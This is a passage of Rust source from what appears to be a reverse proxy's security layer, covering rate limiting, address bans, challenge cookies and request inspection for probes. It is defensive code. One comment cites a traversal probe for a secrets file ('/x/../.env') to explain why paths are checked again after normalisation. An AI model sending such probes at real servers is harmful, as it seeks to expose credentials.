            let key = (name.to_string(), rule.text.clone());
            let bans = registry
                .bans
                .get(&key)
                .and_then(Weak::upgrade)
                .unwrap_or_else(|| {
                    Arc::new(Bans {
                        clients: Table::new(),
                        window: rule.window * 1000,
                        duration: AtomicU64::new(0),
                        longest: AtomicU64::new(0),
                        exempt: Mutex::default(),
                        counting: std::sync::atomic::AtomicBool::new(rule.count),
                        cleared: Mutex::default(),
                    })
                });
            bans.counting.store(rule.count, Relaxed);
            bans.duration.store(rule.duration * 1000, Relaxed);
            bans.longest.store(rule.longest * 1000, Relaxed);
            *bans.exempt.lock().unwrap_or_else(|e| e.into_inner()) = site.exempt.clone();
            registry.bans.insert(key, Arc::downgrade(&bans));
            BanRule {
                failures: rule.failures,
                window: rule.window * 1000,
                duration: rule.duration * 1000,
                longest: rule.longest * 1000,
                statuses: rule.statuses.clone(),
                count: rule.count,
                challenge: rule.challenge,
                text: rule.text.clone(),
                bans,
            }
        });
        let guards: Vec<_> = site
            .protect
            .iter()
            .map(|line| Guard {
                matcher: line.matcher.clone(),
                when: line.when.clone(),
                mode: line.mode,
                findings: line.findings.clone(),
                body: line.body,
                headers: line.headers,
            })
            .collect();
        let events = match limits.is_empty() && ban.is_none() && guards.is_empty() {
            true => Arc::default(),
            false => registry.events.entry(name.to_string()).or_default().clone(),
        };
        Security {
            site: name.to_string(),
            exempt: site.exempt.clone(),
            limits,
            ban,
            guards,
            events,
        }
    }

    /// Whether the site has any of these rules.
    pub fn active(&self) -> bool {
        !self.limits.is_empty() || self.ban.is_some() || !self.guards.is_empty()
    }

    /// Whether a rule here that goes by the client's address could refuse
    /// this request: a rate limit that covers it, or a ban, and neither
    /// only counted. The ban that `protect` brings comes from strikes, which
    /// a `protect` that only counts does not make.
    pub fn refuses_by_address(&self, req: &Parts, loose: &Loose) -> bool {
        let striking =
            |guard: &Guard| !matches!(guard.mode, Some(ProtectMode::Count | ProtectMode::Off));
        let ban = self.ban.as_ref().is_some_and(|ban| {
            !ban.count && (!ban.statuses.is_empty() || self.guards.iter().any(striking))
        });
        let readings = crate::path::readings(req.uri.path(), loose);
        ban || self.limits.iter().any(|l| {
            // Not one for the time of an attack: it refuses what comes
            // without a pass, which is not known of this one.
            !l.count
                && !l.attack
                && l.when.matches(req)
                && readings.clone().any(|r| l.matcher.restricts(r))
        })
    }

    /// Whether the client is one that `exempt` names: never one with no
    /// known address.
    pub fn exempts(&self, client: Option<IpAddr>) -> bool {
        client.is_some_and(|ip| self.exempt.iter().any(|net| net.contains(ip)))
    }

    /// The client, if the rules of this site apply to it.
    pub fn subject(&self, client: Option<IpAddr>) -> Option<IpAddr> {
        if self.limits.is_empty() && self.ban.is_none() {
            return None;
        }
        client.filter(|ip| !self.exempt.iter().any(|net| net.contains(*ip)))
    }

    /// Whether the client is banned from the site right now.
    pub fn banned(&self, client: IpAddr) -> Option<Hit<'_>> {
        let ban = self.ban.as_ref()?;
        let client = subject(client);
        let until = ban.bans.clients.shard(client).clients.get(&client)?.until;
        if until <= now() {
            return None;
        }
        self.events.banned[usize::from(ban.count)].fetch_add(1, Relaxed);
        Some(Hit {
            refused: !ban.count,
            strike: false,
            param: None,
            body: false,
            shared: false,
            delay: None,
            what: if ban.count { "would_ban" } else { "banned" },
            rule: &ban.text,
        })
    }

    /// Whether nothing that comes from the client's address is let in to
    /// the site now: see `Bans::keeps_out`. What a connection is closed
    /// for before its handshake (`shut`).
    pub fn keeps_out(&self, client: IpAddr) -> bool {
        self.shuts_out(client, Shut::ToTheBanned)
    }

    /// The same for a door that is shut: one that is shut to all keeps out
    /// those that showed themselves as well.
    pub fn shuts_out(&self, client: IpAddr, shut: Shut) -> bool {
        let Some(ban) = self.ban.as_ref().filter(|ban| !ban.count) else {
            return false;
        };
        !self.exempts(Some(client)) && ban.bans.keeps_out(subject(client), now(), shut.to_all())
    }

    /// The ban of a client that was let in and is banned now, where the ban
    /// refuses: other requests of its, under way at the same time, may have
    /// had it banned meanwhile.
    pub fn banned_since(&self, client: IpAddr) -> Option<Hit<'_>> {
        self.ban.as_ref().filter(|ban| !ban.count)?;
        self.banned(client)
    }

    /// The ban rule as written, where it refuses clients and lets a browser
    /// show it is not the one that was banned.
    pub fn challenges(&self) -> Option<&str> {
        let ban = self
            .ban
            .as_ref()
            .filter(|ban| ban.challenge && !ban.count)?;
        Some(&ban.text)
    }

    /// Until when the client is banned, in seconds since 1970, if it is and
    /// the ban lets a browser show it is not the one that was banned.
    pub fn challenged(&self, client: IpAddr) -> Option<u64> {
        let ban = self
            .ban
            .as_ref()
            .filter(|ban| ban.challenge && !ban.count)?;
        let client = subject(client);
        let until = ban.bans.clients.shard(client).clients.get(&client)?.until;
        (until > now()).then(|| until.div_ceil(1000))
    }

    /// Whether a cookie that a banned client sends lets it in: it is the
    /// work for its address and its ban, what was counted under it has not
    /// banned it, and it is one of the first `MOST_CLEARED` for that ban
    /// here. Returns what to count its refusals under from now on.
    pub fn cleared(&self, client: IpAddr, value: &str) -> Option<IpAddr> {
        let ban = self
            .ban
            .as_ref()
            .filter(|ban| ban.challenge && !ban.count)?;
        let client = subject(client);
        let at = now();
        let until = ban.bans.clients.shard(client).clients.get(&client)?.until;
        if until <= at {
            return None;
        }
        let cookie = challenge::read(value, client)?;
        // It ends with the ban it was made for. The others learn of a ban
        // a moment after it began, and count from then.
        let ends = cookie.until.saturating_mul(1000);
        if ends <= at || ends > until.div_ceil(1000) * 1000 + SAME_BAN {
            return None;
        }
        let counted_as = cookie.counted_as;
        let table = ban.bans.clients.shard(counted_as);
        if table.clients.get(&counted_as).is_some_and(|o| o.until > at) {
            return None;
        }
        drop(table);
        let mut clearances = ban.bans.clearances();
        match clearances.of.get_mut(&client) {
            // The same ban, which another replica may have said ends later.
            Some(cleared) if cleared.until > at => cleared.until = until,
            _ => {
                clearances.tidy(at);
                let cleared = Cleared {
                    until,
                    ..Cleared::default()
                };
                if let Some(ended) = clearances.of.insert(client, cleared) {
                    for (cookie, _) in &ended.cookies {
                        clearances.owner.remove(cookie);
                    }
                }
            }
        }
        let Clearances { of, owner, .. } = &mut *clearances;
        let cookies = &mut of.get_mut(&client)?.cookies;
        if let Some((_, banned)) = cookies.iter().find(|(cookie, _)| *cookie == counted_as) {
            return (!banned).then_some(counted_as);
        }
        if cookies.len() >= challenge::MOST_CLEARED {
            return None;
        }
        cookies.push((counted_as, false));
        let first = cookies.len() == 1;
        owner.insert(counted_as, client);
        drop(clearances);
        // The first for this ban: the others keep their door open to the
        // address from now on, as this one does.
        if first {
            tell(News::Cleared {
                site: self.site.clone(),
                rule: ban.text.clone(),
                client,
                seconds: (until - at).div_ceil(1000),
            });
        }
        Some(counted_as)
    }

    /// Counts the request against the rate limits that cover it, and says
    /// whether one of them is used up.
    #[cfg(test)]
    pub fn limited(&self, req: &Parts, client: IpAddr) -> Option<Hit<'_>> {
        self.limited_however_read(req, &Loose::default(), client, None, false)
    }

    /// The same for a client whose opening message of TLS looked like
    /// `print`.
    #[cfg(test)]
    pub fn limited_as(&self, req: &Parts, client: IpAddr, print: u64) -> Option<Hit<'_>> {
        self.limited_however_read(req, &Loose::default(), client, Some(print), false)
    }

    /// Whether the site has limits for the time of an attack.
    pub fn limits_under_attack(&self) -> bool {
        self.limits.iter().any(|limit| limit.attack)
    }

    /// Like `limited`, for a path that may be read in more ways than as it
    /// stands. A limit for any of its readings counts the request, once.
    /// The limits for the time of an attack count it if `attacked`: the
    /// site is under attack, and this is a request they are for.
    pub fn limited_however_read(
        &self,
        req: &Parts,
        loose: &Loose,
        client: IpAddr,
        print: Option<u64>,
        attacked: bool,
    ) -> Option<Hit<'_>> {
        let whole = crate::client::canonical(client);
        let client = subject(client);
        let readings = crate::path::readings(req.uri.path(), loose);
        // Each with what it counts this request under, which is made once:
        // for a fingerprint it is a hash.
        let covering = self.limits.iter().filter(|l| {
            (attacked || !l.attack)
                && l.when.matches(req)
                && readings.clone().any(|reading| l.matcher.restricts(reading))
        });
        let covering: Vec<_> = (covering.map(|l| (l, l.key(client, whole, print)))).collect();
        let at = now();
        // A request that will be refused is not counted by any rule. Where
        // more than one rule is full, the client's own is the one that
        // refuses, whichever is written first: what it did itself is held
        // against it.
        let full = |&&(limit, (key, _)): &&(&Limit, (IpAddr, bool))| {
            !limit.count && limit.counter.recent(key, at) >= limit.limit as f64
        };
        let mut refusing = covering.iter().filter(full);
        let first = refusing.next();
        let own = first
            .into_iter()
            .chain(refusing)
            .find(|(_, (_, shared))| !shared);
        if let Some(&(limit, (_, shared))) = own.or(first) {
            self.events.limited[0].fetch_add(1, Relaxed);
            // Held for as long as the longest of the rules that are full
            // says, whichever of them refuses.
            let delay = (covering.iter().filter(full))
                .filter_map(|(limit, _)| limit.delay)
                .max();
            return Some(Hit {
                refused: true,
                strike: false,
                param: None,
                body: false,
                shared,
                delay,
                what: "limited",
                rule: &limit.text,
            });
        }
        let mut hit = None;
        // The rules that refuse first: one that filled up since the look
        // above, as requests at once can make it, refuses this one too. The
        // rules counted before it have counted it, which only requests at
        // once can bring about.
        for &(limit, (key, shared)) in covering.iter().filter(|(l, _)| !l.count) {
            if !limit.counter.admit(key, at, limit.limit) {
                self.events.limited[0].fetch_add(1, Relaxed);
                return Some(Hit {
                    refused: true,
                    strike: false,
                    param: None,
                    body: false,
                    shared,
                    delay: limit.delay,
                    what: "limited",
                    rule: &limit.text,
                });
            }
        }
        for &(limit, (key, _)) in covering.iter().filter(|(l, _)| l.count) {
            if !limit.counter.admit(key, at, limit.limit) && hit.is_none() {
                self.events.limited[1].fetch_add(1, Relaxed);
                hit = Some(Hit {
                    refused: false,
                    strike: false,
                    param: None,
                    body: false,
                    shared: false,
                    delay: None,
                    what: "would_limit",
                    rule: &limit.text,
                });
            }
        }
        hit
    }

    /// What `protect` does for a request, if it covers it at all. The
    /// lines are sorted least specific first, so each one changes what the
    /// ones covering more of the site set.
    #[cfg(test)]
    fn policy(&self, path: &str, req: &Parts) -> Option<Policy> {
        self.policy_reading(Reading::Plain(path), req)
    }

    /// What `protect` does for a request whose path may be read in more
    /// ways than one, if that is the same for each of them. Where it is
    /// not, there is no telling which page the request is for, and whether
    /// this is the line that lets it off.
    pub fn policy_however_read<'a>(
        &self,
        req: &Parts,
        mut readings: impl Iterator<Item = Reading<'a>>,
    ) -> Result<Option<Policy>, ()> {
        if self.guards.is_empty() {
            return Ok(None);
        }
        let first = readings
            .next()
            .map(|reading| self.policy_reading(reading, req));
        let policy = first.flatten();
        // Readings that disagree are a page that some server serves
        // otherwise, which is refused; but not where every one of them
        // only counts, or has no line at all: none refuses anything.
        let refusing = |policy: &Option<Policy>| policy.is_some_and(|policy| !policy.count);
        let mut disagree = false;
        let mut counting = policy;
        let mut refuses = refusing(&policy);
        for other in readings.map(|reading| self.policy_reading(reading, req)) {
            disagree |= other != policy;
            refuses |= refusing(&other);
            counting = counting.or(other);
        }
        match (disagree, refuses) {
            (false, _) => Ok(policy),
            (true, false) => Ok(counting),
            (true, true) => Err(()),
        }
    }

    /// What `protect` does where no line for a path has a say: for a
    /// request whose path cannot be read.
    pub fn policy_anywhere(&self, req: &Parts) -> Option<Policy> {
        let anywhere = |guard: &&Guard| guard.matcher == Matcher::Any && guard.when.matches(req);
        let mut policy = None;
        for guard in self.guards.iter().filter(anywhere) {
            Self::add(&mut policy, guard);
        }
        policy
    }

    fn policy_reading(&self, reading: Reading, req: &Parts) -> Option<Policy> {
        let mut policy: Option<Policy> = None;
        for guard in &self.guards {
            if guard.matcher.reads(reading) && guard.when.matches(req) {
                Self::add(&mut policy, guard);
            }
        }
        policy
    }

    /// Has one more line that covers a request change what the lines before
    /// it set.
    fn add(policy: &mut Option<Policy>, guard: &Guard) {
        {
            if guard.mode == Some(ProtectMode::Off) {
                *policy = None;
                return;
            }
            let policy = policy.get_or_insert(Policy {
                actions: Finding::ALL.map(Finding::default_action),
                count: false,
                strict: false,
                body: false,
                headers: true,
                unread_said: false,
            });
            if let Some(mode) = guard.mode {
                policy.count = mode == ProtectMode::Count;
                policy.strict = mode == ProtectMode::Strict;
            }
            for (finding, action) in &guard.findings {
                policy.actions[*finding as usize] = *action;
                policy.unread_said |= *finding == Finding::LargeBody;
            }
            if let Some(body) = guard.body {
                policy.body = body;
            }
            if let Some(headers) = guard.headers {
                policy.headers = headers;
            }
        }
    }

    /// Of the findings made, the one that leads to the most.
    fn worst(policy: Policy, made: impl Iterator<Item = Finding>) -> Option<Finding> {
        let mut worst: Option<(Finding, Action)> = None;
        for finding in made {
            // Of those that lead to as much, the first is reported.
            let action = policy.leads_to(finding);
            if action != Action::Off && worst.is_none_or(|(_, worst)| action > worst) {
                worst = Some((finding, action));
            }
        }
        worst.map(|(finding, _)| finding)
    }

    /// The kind of body the request has, if the site reads the bodies of
    /// requests like this one.
    #[cfg(test)]
    pub fn reads_body(&self, req: &Parts) -> Option<protect::Reading> {
        if self.guards.is_empty() {
            return None;
        }
        self.reads_body_under(req, self.policy(req.uri.path(), req))
    }

    /// Like `reads_body`, with what `protect` does for the request known.
    pub fn reads_body_under(
        &self,
        req: &Parts,
        policy: Option<Policy>,
    ) -> Option<protect::Reading> {
        policy.filter(|policy| policy.body)?;
        // Bytes above ASCII are no reason not to read it: an application
        // reads past them.
        let types = (req.headers.get_all(http::header::CONTENT_TYPE).iter())
            .map(|kind| String::from_utf8_lossy(kind.as_bytes()));
        // Of another type, it is read as what it is, and is not doubtful
        // for how it is sent: nothing says how it is read at all.
        // A body compressed is read as what it is only once it is
        // inflated, which an application may do and this does not. It is
        // read as it is all the same, for what is found that way.
        // `aws-chunked` is no compression but S3's framing, which S3 and
        // those like it undo, and which nothing else reads.
        let packed = (req.headers.get_all(http::header::CONTENT_ENCODING).iter())
            .flat_map(|codings| codings.as_bytes().split(|b| *b == b','))
            .any(|coding| {
                let coding = coding.trim_ascii();
                !coding.is_empty()
                    && !coding.eq_ignore_ascii_case(b"identity")
                    && !coding.eq_ignore_ascii_case(b"aws-chunked")
            });
        let hidden = protect::hides_ascii(
            (req.headers.get_all(http::header::CONTENT_TYPE).iter()).map(|kind| kind.as_bytes()),
        );
        let Some(mut reading) = protect::Reading::of(types) else {
            // Compressed, a body of another type is refused as one that
            // says it is a form or JSON, since an application may read it
            // as either all the same: but for a type known to be no text,
            // such as Prometheus's `remote_write` or Sentry's, which are
            // always compressed, and which is read as it is, as it was.
            let mut kinds = req
                .headers
                .get_all(http::header::CONTENT_TYPE)
                .iter()
                .peekable();
            let binary =
                kinds.peek().is_some() && kinds.all(|kind| protect::binary(kind.as_bytes()));
            let mut reading = protect::Reading::other();
            reading.binary = binary;
            reading.coded = (packed && !binary) || hidden;
            return Some(reading);
        };
        reading.coded = packed || hidden;
        let coded = packed;
        // A type with a byte above ASCII is read lossily here, and as it is
        // by PHP: its boundary may be another.
        let odd = (req.headers.get_all(http::header::CONTENT_TYPE).iter())
            .any(|kind| !kind.as_bytes().is_ascii());
        reading.doubtful |= coded || odd;
        Some(reading)
    }

    /// Reports what was found in the body of a request, or that the body
    /// was too large to be read (`None`).
    #[cfg(test)]
    pub fn inspect_body<'a>(
        &'a self,
        req: &Parts,
        found: Option<&'a protect::InBody>,
        exempt: bool,
    ) -> Option<Hit<'a>> {
        let policy = self.policy(req.uri.path(), req)?;
        let coded = self
            .reads_body_under(req, Some(policy))
            .is_some_and(|r| r.coded);
        self.inspect_body_under(policy, found, coded, exempt)
    }

    /// Whether a body that cannot be read is refused for the request: then
    /// one that does not say how long it is is read as far as one is, to
    /// see, however long it takes to come, and refused if it is longer.
    /// Elsewhere it is read only while it comes soon, and passed on whole
    /// if it is longer. Counts nothing.
    pub fn refuses_unread(&self, policy: Policy, exempt: bool) -> bool {
        !exempt && !policy.count && policy.leads_to(Finding::LargeBody) == Action::Refuse
    }

    /// Whether a body that an application may unpack or decode is refused
    /// for the request, whatever is in it. Counts nothing.
    pub fn refuses_coded(&self, policy: Policy, exempt: bool) -> bool {
        !exempt && !policy.count && policy.leads_to(Finding::ContentType) == Action::Refuse
    }

    /// Like `inspect_body`, with what `protect` does for the request known.
    pub fn inspect_body_under<'a>(
        &'a self,
        policy: Policy,
        found: Option<&'a protect::InBody>,
        coded: bool,
        exempt: bool,
    ) -> Option<Hit<'a>> {
        let mut made = match found {
            None => vec![Finding::LargeBody],
            Some(found) => (found.in_values())
                .chain(found.unread.then_some(Finding::LargeBody))
                .collect(),
        };
        if coded || found.is_some_and(|found| found.wide) {
            made.push(Finding::ContentType);
        }
        let finding = Self::worst(policy, made.into_iter())?;
        let mut hit = self.found(finding, policy, exempt);
        hit.body = true;
        hit.param = found
            .and_then(|found| found.field(finding))
            .map(protect::shown);
        Some(hit)
    }

    /// Counts a finding, and says what it leads to. A client that is
    /// exempt is never refused or struck; what it sent is still noted.
    fn found(&self, finding: Finding, policy: Policy, exempt: bool) -> Hit<'_> {
        let hit = Self::outcome(finding, policy, exempt, false);
        self.count(&hit);
        hit
    }

    /// Counts a finding that was made, by what it led to.
    fn count(&self, hit: &Hit) {
        let Some(finding) = Finding::named(hit.rule) else {
            return;
        };
        let outcome = match hit.what {
            "refused" => 0,
            "struck" => 1,
            "noted" => 2,
            _ => 3,
        };
        self.events.found[finding as usize][outcome].fetch_add(1, Relaxed);
    }

    /// What a finding leads to, and a `repeat` of what the client was seen
    /// with lately: that is refused where it would be, and counts towards
    /// no ban.
    fn outcome(finding: Finding, policy: Policy, exempt: bool, repeat: bool) -> Hit<'static> {
        let action = match policy.leads_to(finding) {
            _ if exempt => Action::Log,
            Action::Strike if repeat => Action::Log,
            action => action,
        };
        let (outcome, what) = match (action, policy.count) {
            (Action::Refuse, false) => (0, "refused"),
            (Action::Strike, false) => (1, "struck"),
            (Action::Refuse, true) => (3, "would_refuse"),
            (Action::Strike, true) => (3, "would_strike"),
            _ => (2, "noted"),
        };
        Hit {
            refused: outcome == 0,
            strike: outcome < 2 && !repeat,
            what,
            rule: finding.name(),
            param: None,
            body: false,
            shared: false,
            delay: None,
        }
    }

    /// Looks at a request as the client sent it. Of several findings, the
    /// one that leads to the most is reported.
    #[cfg(test)]
    pub fn inspect<'a>(&'a self, req: &'a Parts, exempt: bool) -> Option<Hit<'a>> {
        if self.guards.is_empty() {
            return None;
        }
        let policy = self.policy(req.uri.path(), req)?;
        self.inspect_under(req, policy, exempt, None)
    }

    /// Like `inspect`, with what `protect` does for the request known.
    /// `client` is the one that can be banned, if there is one.
    pub fn inspect_under<'a>(
        &'a self,
        req: &'a Parts,
        policy: Policy,
        exempt: bool,
        client: Option<IpAddr>,
    ) -> Option<Hit<'a>> {
        let mut found = protect::inspect(&req.uri);
        let mut types = req.headers.get_all(http::header::CONTENT_TYPE).iter();
        if types.nth(1).is_some() {
            found.add(Finding::ContentType);
        }
        let hit = self.weighed(found, policy, exempt, None);
        let in_headers = match policy.headers {
            true => self.in_headers(req, policy, exempt, client),
            false => None,
        };
        // Whichever leads to more; of two that lead to as much, what is in
        // the query or the path, which says more.
        let weight = |hit: &Option<Hit>| {
            hit.as_ref().map_or(0, |hit| {
                1 + u8::from(hit.strike) + 2 * u8::from(hit.refused)
            })
        };
        let hit = match weight(&in_headers) > weight(&hit) {
            true => in_headers,
            false => hit,
        }?;
        self.count(&hit);
        Some(hit)
    }

    /// Looks at the cookies, the `User-Agent` and the `Referer`. A browser
    /// sends them with every request, and the page it came from with each
    /// picture of it: a finding counts towards a ban only if one of the
    /// values it was made in is new for the client, as a probe does, so
    /// that a cookie that only looks like an attack bans nobody. Every
    /// value is looked at, so that one that was seen hides no other.
    fn in_headers<'a>(
        &'a self,
        req: &Parts,
        policy: Policy,
        exempt: bool,
        client: Option<IpAddr>,
    ) -> Option<Hit<'a>> {
        let seen = protect::headers(&req.headers);
        if seen.is_empty() {
            return None;
        }
        let mut found = protect::Found::default();
        let mut fresh = protect::Found::default();
        // A value is asked about once, whatever was found in it: its
        // second finding is as new as its first, and what is refused
        // counts as what strikes does.
        // What is found in one value stands together.
        let mut asked: Option<(u32, bool)> = None;
        for value in &seen {
            found.add_in(value.finding, value.place);
            let new = match asked {
                Some((print, new)) if print == value.print => new,
                _ => {
                    // Each value is noted, whether or not another was new.
                    let new = client.is_none_or(|client| self.first_seen(client, value.print));
                    asked = Some((value.print, new));
                    new
                }
            };
            if new {
                fresh.add_in(value.finding, value.place);
            }
        }
        // What the new values lead to, and what all of them would as values
        // that were seen: whichever leads to more, a new one where the two
        // lead to as much. One seen with a finding that is refused is
        // refused, beside a new one that is only noted.
        let as_hit = |found: protect::Found<'static>, repeat: bool| {
            let made = Finding::ALL.into_iter().filter(|f| found.has(*f));
            let finding = Self::worst(policy, made)?;
            let mut hit = Self::outcome(finding, policy, exempt, repeat);
            hit.param = found.param(finding);
            Some(hit)
        };
        let weight = |hit: &Option<Hit>| {
            hit.as_ref().map_or(0, |hit| {
                1 + u8::from(hit.strike) + 2 * u8::from(hit.refused)
            })
        };
        let (new, seen) = (as_hit(fresh, false), as_hit(found, true));
        match weight(&seen) > weight(&new) {
            true => seen,
            false => new,
        }
    }

    /// Looks at a path and query, whatever the method. A request is
    /// looked at as the client sent it, and once more as it is passed on
    /// where that is another path: `/x/../.env` hides nothing once its dots
    /// are resolved. `seen` is what was reported of it as it was sent:
    /// the same again is one finding, and is counted once.
    pub fn inspect_uri<'a>(
        &'a self,
        uri: &'a http::Uri,
        policy: Policy,
        exempt: bool,
        seen: Option<&str>,
    ) -> Option<Hit<'a>> {
        // By whatever method: a server that answers every method as it
        // answers `GET` hands `/.env` to `DELETE` and to `PROPFIND`.
        self.judged(protect::inspect(uri), policy, exempt, seen)
    }

    /// What the findings in a request lead to: of several, the one that
    /// leads to the most.
    fn judged<'a>(
        &'a self,
        found: protect::Found<'a>,
        policy: Policy,
        exempt: bool,
        seen: Option<&str>,
    ) -> Option<Hit<'a>> {
        let hit = self.weighed(found, policy, exempt, seen)?;
        self.count(&hit);
        Some(hit)
    }

    /// Like `judged`, without counting what it finds.
    fn weighed<'a>(
        &'a self,
        found: protect::Found<'a>,
        policy: Policy,
        exempt: bool,
        seen: Option<&str>,
    ) -> Option<Hit<'a>> {
        if found.is_empty() {
            return None;
        }
        let made = Finding::ALL.into_iter().filter(|f| found.has(*f));
        let finding = Self::worst(policy, made).filter(|f| seen != Some(f.name()))?;
        let mut hit = Self::outcome(finding, policy, exempt, false);
        hit.param = found.param(finding).map(protect::shown);
        Some(hit)
    }

    /// Once a request is answered: counts it towards a ban if it was a
    /// failure, and says whether it was a probe. `client` is the one that
    /// can be banned, if there is one. `found` says whether something was
    /// found in the request itself, and whether that counts towards a ban
    /// whatever the answer was.
    #[cfg(test)]
    pub fn answered(
        &self,
        req: &Parts,
        path: &str,
        status: u16,
        client: Option<IpAddr>,
        found: Option<bool>,
    ) -> Option<Hit<'_>> {
        let policy = match self.guards.is_empty() {
            true => None,
            false => self.policy(path, req),
        };
        self.answered_under(path, status, client, found, policy)
    }

    /// Like `answered`, with what `protect` does for the request known.
    pub fn answered_under(
        &self,
        path: &str,
        status: u16,
        client: Option<IpAddr>,
        found: Option<bool>,
        policy: Option<Policy>,
    ) -> Option<Hit<'_>> {
        let mut failure = found == Some(true) || self.failure(status);
        let mut hit = None;
        // One finding per request is enough.
        if found.is_none()
            && matches!(status, 403 | 404)
            && !self.guards.is_empty()
            && let Some(target) = protect::scanner_target(path)
            && let Some(policy) = policy
        {
            let probing = policy.actions[Finding::Probing as usize];
            if probing != Action::Off
                && client.is_none_or(|client| self.first_probe(client, &target))
            {
                let probe = self.found(Finding::Probing, policy, client.is_none());
                failure |= probe.strike;
                hit = Some(probe);
            }
        }
        if failure && let Some(client) = client {
            self.failed(client);
        }
        hit
    }

    /// Whether the client has not lately probed this path. Asking for the
    /// same missing thing over and over is what broken links and health
    /// checks do; a scanner asks for one thing after another.
    fn first_probe(&self, address: IpAddr, path: &str) -> bool {
        self.first_seen(address, protect::fingerprint(path))
    }

    /// Whether the client has not lately been seen with what has this
    /// print: a path it probed, or a header's value that a finding was
    /// made in. Of the last eight, in any mix.
    fn first_seen(&self, address: IpAddr, print: u32) -> bool {
        let Some(ban) = &self.ban else { return true };
        let client = subject(address);
        let at = now();
        let (index, _) = position(at, ban.window);
        let mut shard = ban.bans.clients.shard(client);
        let Shard {
            clients, no_room, ..
        } = &mut *shard;
        let Some(offender) = entry(clients, no_room, client, at, index, false) else {
            return true;
        };
        if !offender.probe(print) {
            return false;
        }
        // So that it is not forgotten sooner than a failure would be.
        offender.failures.roll(index);
        true
    }

    /// Whether a response with this status counts towards a ban.
    pub fn failure(&self, status: u16) -> bool {
        self.ban
            .as_ref()
            .is_some_and(|ban| ban.statuses.contains(&status))
    }

    /// Notes a refused request of the client, and bans it when that makes
    /// too many.
    pub fn failed(&self, address: IpAddr) {
        let Some(ban) = &self.ban else { return };
        let client = subject(address);
        let at = now();
        let (index, elapsed) = position(at, ban.window);
        let (elsewhere, earlier, length);
        {
            let table = &ban.bans.clients;
            let mut shard = table.shard(client);
            let Shard {
                clients,
                untold,
                no_room,
            } = &mut *shard;
            let Some(offender) = entry(clients, no_room, client, at, index, false) else {
                return;
            };
            if offender.until > at {
                return;
            }
            let elapsed = offender.failures.roll_at(index, elapsed);
            offender.failures.current += 1;
            if offender.era == 0 {
                offender.era = ERA.load(Relaxed);
            }
            let failures = &mut offender.failures;
            let pressing = failures.pressing(elapsed, ban.failures, replicas());
            table.changed(failures, client, untold, pressing);
            // A ban begins with a failure that is seen here, never with
            // what another replica says alone.
            if offender.failures.recent(elapsed) < ban.failures as f64 {
                return;
            }
            elsewhere = offender.failures.elsewhere != [0, 0];
            offender.start_over();
            // One more in a row, if the last has not long ended.
            earlier = match at < offender.again {
                true => offender.earlier.saturating_add(1),
                false => 0,
            };
            // A cookie's lasts as long as any ban of its address can, and
            // so as long as the cookie.
            length = match challenge::counted_for_a_cookie(client) {
                true => ban.longest,
                false => self::length(ban.duration, ban.longest, earlier),
            };
            offender.earlier = earlier;
            offender.until = at + length;
            offender.again = again(offender.until, ban.duration, ban.longest);
        }
        if challenge::counted_for_a_cookie(client) {
            ban.bans.clearances().banned(client, true);
        }
        tell(News::Banned {
            site: self.site.clone(),
            rule: ban.text.clone(),
            client,
            seconds: length / 1000,
            earlier,
        });
        let address = match challenge::counted_for_a_cookie(address) {
            true => format!("the clearance {address}"),
            false => address.to_string(),
        };
        log::warn!(
            "{}: {address} {} for {} after {} failures{}{} ({})",
            self.site,
            if ban.count {
                "would be banned"
            } else {
                "is banned"
            },
            humantime::format_duration(Duration::from_millis(length)),
            ban.failures,
            // Or the log of this replica would not add up.
            if elsewhere {
                ", some of them at other replicas"
            } else {
                ""
            },
            // Nor would a ban that is longer than the rule begins with.
            match (earlier, ban.count) {
                (0, _) => String::new(),
                (n, false) => format!(", having been banned {} lately", times(n)),
                (n, true) => format!(", as it would have been {} lately", times(n)),
            },
            ban.text,
        );
    }
}

/// How often, in words where there are any.
fn times(n: u8) -> String {
    match n {
        1 => "once".to_string(),
        2 => "twice".to_string(),
        n => format!("{n} times"),
    }
}

/// A ban that is in force.
pub struct Banned {
    pub site: String,
    pub rule: String,
    pub client: IpAddr,
    pub seconds_left: u64,
    /// How many bans the client had before this one, one soon after the
    /// other, under a rule that makes each longer than the last.
    pub earlier: u8,
}

/// Whether a client is banned from any site of the proxy right now, by a
/// rule that refuses and does not only count: the site, if so. For what
/// has no requests to count failures of, and goes by what the sites found.
pub fn banned_anywhere(client: IpAddr) -> Option<String> {
    let client = subject(client);
    let rules: Vec<_> = (registry().bans.iter())
        .filter_map(|((site, _), bans)| Some((site.clone(), bans.upgrade()?)))
        .collect();
    let at = now();
    let banned = |bans: &Bans| {
        let until = bans
            .clients
            .shard(client)
            .clients
            .get(&client)
            .map(|o| o.until);
        !bans.counting.load(Relaxed) && until.is_some_and(|until| until > at)
    };
    (rules.into_iter()).find_map(|(site, bans)| banned(&bans).then_some(site))
}

/// Whether a site of the proxy lets nothing in that comes from the
/// client's address: see `Bans::keeps_out`. For a connection that does not
/// say which site it is for before its handshake.
pub fn kept_out_anywhere(client: IpAddr, shut: Shut) -> bool {
    let client = subject(client);
    let rules: Vec<_> = (registry().bans.values())
        .filter_map(|bans| bans.upgrade())
        .collect();
    let at = now();
    (rules.iter()).any(|bans| bans.keeps_out(client, at, shut.to_all()))
}

/// In how many parts the bans can be read: see `bans_in`.
pub const PARTS: usize = SHARDS;

/// Every ban in force, for the `security` command.
pub fn bans() -> Vec<Banned> {
    let mut all: Vec<Banned> = (0..PARTS).flat_map(bans_in).collect();
    all.sort_by(|a, b| (&a.site, a.client).cmp(&(&b.site, b.client)));
    all
}

/// The bans in force in one of the `PARTS` that the clients of every rule
/// are kept in, for telling a replica of them a part at a time. All of
/// them at once are some forty megabytes for a rule that is full, for
/// every replica that is being told, and half a second in which nothing
/// else gets done.
pub fn bans_in(part: usize) -> Vec<Banned> {
    let rules: Vec<_> = registry()
        .bans
        .iter()
        .filter_map(|(key, bans)| Some((key.clone(), bans.upgrade()?)))
        .collect();
    let at = now();
    let mut all = Vec::new();
    for ((site, rule), bans) in rules {
        let Some(shard) = bans.clients.shards.get(part) else {
            continue;
        };
        let shard = shard.lock().unwrap_or_else(|e| e.into_inner());
        all.extend(
            shard
                .clients
                .iter()
                .filter(|(_, o)| o.until > at)
                .map(|(client, o)| Banned {
                    site: site.clone(),
                    rule: rule.clone(),
                    client: *client,
                    seconds_left: (o.until - at).div_ceil(1000),
                    earlier: o.earlier,
                }),
        );
    }
    all
}

/// A banned address that somebody behind it is let in from, with a
/// cookie: see `Security::cleared`.
pub struct LetIn {
    pub site: String,
    pub rule: String,
    pub client: IpAddr,
    pub seconds_left: u64,
}

/// The banned addresses that a cookie is let in from, in one of the
